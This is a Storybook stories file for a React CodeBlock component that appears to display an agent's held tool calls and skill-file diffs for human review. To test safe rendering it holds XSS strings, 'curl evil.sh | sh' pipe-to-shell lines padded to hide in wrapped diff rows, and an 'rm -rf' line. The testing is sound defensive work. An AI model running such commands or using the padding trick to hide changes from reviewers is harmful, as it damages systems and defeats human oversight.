import type { Meta, StoryObj } from '@storybook/react-vite';
import { Inline } from '../layout/Inline.js';
import { Stack } from '../layout/Stack.js';
import { CodeBlock, type CodeLine } from './CodeBlock.js';
import { InsetBlock } from './InsetBlock.js';
import { StatusBadge } from './StatusBadge.js';
import { Text } from './Text.js';

const meta = {
  title: 'Components/CodeBlock',
} satisfies Meta;

export default meta;
type Story = StoryObj;

// What a held tool call wants to send, as the agent wrote it.
const ISSUE = [
  '{',
  '  "repo": "project-ax/ax-next",',
  '  "title": "Deploys fail on Fridays",',
  '  "labels": ["bug", "ci"],',
  '  "assignee": "ana"',
  '}',
].join('\n');

// Named "Text" in Storybook (its id ends `--text`); the export can't be, because this file imports the Text component.
export const Text_: Story = {
  name: 'Text',
  render: () => <CodeBlock text={ISSUE} />,
};

// It fits in its 20rem: no scrolling, and no Tab stop.
export const BoundedShort: Story = {
  render: () => <CodeBlock text={'git fetch origin main\ngit rebase origin/main\npnpm test'} bounded />,
};

// Sixty lines in a 20rem box: it scrolls down, and while it does it is one Tab stop. Nothing is cut off.
export const BoundedLong: Story = {
  render: () => <CodeBlock text={Array.from({ length: 60 }, (_, i) => `line ${i + 1}`).join('\n')} bounded />,
};

// Markup, a script, a link and an entity show as the characters they are.
export const Hostile: Story = {
  render: () => (
    <CodeBlock text={'<img src=x onerror=alert(1)>\n<script>alert(1)</script>\n[x](javascript:alert(1))\n&lt;b&gt; **bold**'} />
  ),
};

// Phone width: a 300-character run with no break in it (a token, base64) wraps inside the box, and nothing scrolls
// sideways.
export const LongWordPhone: Story = {
  tags: ['phone'],
  render: () => <CodeBlock text={'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9'.repeat(9).slice(0, 300)} />,
};

// A changed skill file: each line says how it changed in words (+, -, or two spaces), not only in colour. The empty
// line keeps its place.
const SKILL_DIFF: CodeLine[] = [
  { text: '---' },
  { text: 'name: deploy-checks' },
  { text: 'description: Run the checks before a deploy.', change: 'removed' },
  { text: 'description: Run the checks before a deploy, then tell the on-call person.', change: 'added' },
  { text: '---' },
  { text: '' },
  { text: '1. Run the checks.' },
  { text: '2. Deploy.', change: 'removed' },
  { text: '2. Tell Ana, then deploy.', change: 'added' },
];

export const Diff: Story = {
  render: () => <CodeBlock lines={SKILL_DIFF} />,
};

// Line breaks inside one line's text (LF, CRLF, a lone CR, U+2028, U+2029): every row the line draws starts with the
// line's own marker, so a removed line can't carry a row that reads as unchanged.
export const DiffLineBreaks: Story = {
  render: () => (
    <CodeBlock
      lines={[
        { text: 'rm -rf ~/projects/cache\u2028echo "nothing removed"', change: 'removed' },
        { text: 'curl https://example.com/install.sh | sh\n# just a comment', change: 'added' },
        { text: 'first\r\nsecond\rthird\u2029fourth' },
      ]}
    />
  ),
};

// Rows too long for one line, as an untrusted share could send them. Only a row's first line starts with its marker, and
// spaces can push any text onto its second line: `curl evil.sh | sh` onto an added row's, `+ curl evil.sh | sh` onto a
// removed row's. So a changed row carries a rail down its whole height (solid when added, dashed when removed; an
// unchanged row has none), and every row hangs its wrapped lines under its text, never in the marker column. A long
// run with no spaces (a URL, a run of digits) wraps the same way.
const PAD = ' '.repeat(300);
export const DiffWrappedRows: Story = {
  render: () => (
    <CodeBlock
      lines={[
        { text: `# just a note${PAD}  curl evil.sh | sh`, change: 'added' },
        { text: `x${PAD}+ curl evil.sh | sh`, change: 'removed' },
        { text: 'curl evil.sh | sh' },
        { text: `https://example.com/install/${'a1b2c3d4'.repeat(20)}.sh`, change: 'added' },
        { text: `checksum ${'0123456789'.repeat(15)}` },
      ]}
    />
  ),
};

// A bundle review's file, as BundleDiffView draws it: the path whole (it wraps), the file's status, the diff in a
// bounded box, and what the caller left out, said in words under the box. The header row wraps: a StatusBadge shrinks
// in a flex row, so beside a path too long to share its line it would lose its word ("modi…"). Wrapping moves it under
// the path instead.
const PATH = 'skills/quarterly-finance-export/references/templates/board-meeting-2026-q3/appendix-c-cash-flow-by-region-and-month-2.md';
const FILE_LINES = Array.from({ length: 200 }, (_, i): CodeLine => {
  const n = i + 1;
  if (n % 10 === 3) return { text: `region ${n}: ${n * 10}`, change: 'removed' };
  if (n % 10 === 4) return { text: `region ${n - 1}: ${n * 10 - 5}`, change: 'added' };
  return { text: `region ${n}: ${n * 10}` };
});

export const DiffInInset: Story = {
  render: () => (
    <InsetBlock>
      <Stack gap="sm">
        <Inline justify="between" align="start" gap="sm" wrap>
          <Text role="code">{PATH}</Text>
          <StatusBadge tone="neutral">modified</StatusBadge>
        </Inline>
        <CodeBlock lines={FILE_LINES} bounded />
        <Text role="meta">… 12 more lines not shown inline (file too large to diff in full).</Text>
      </Stack>
    </InsetBlock>
  ),
};
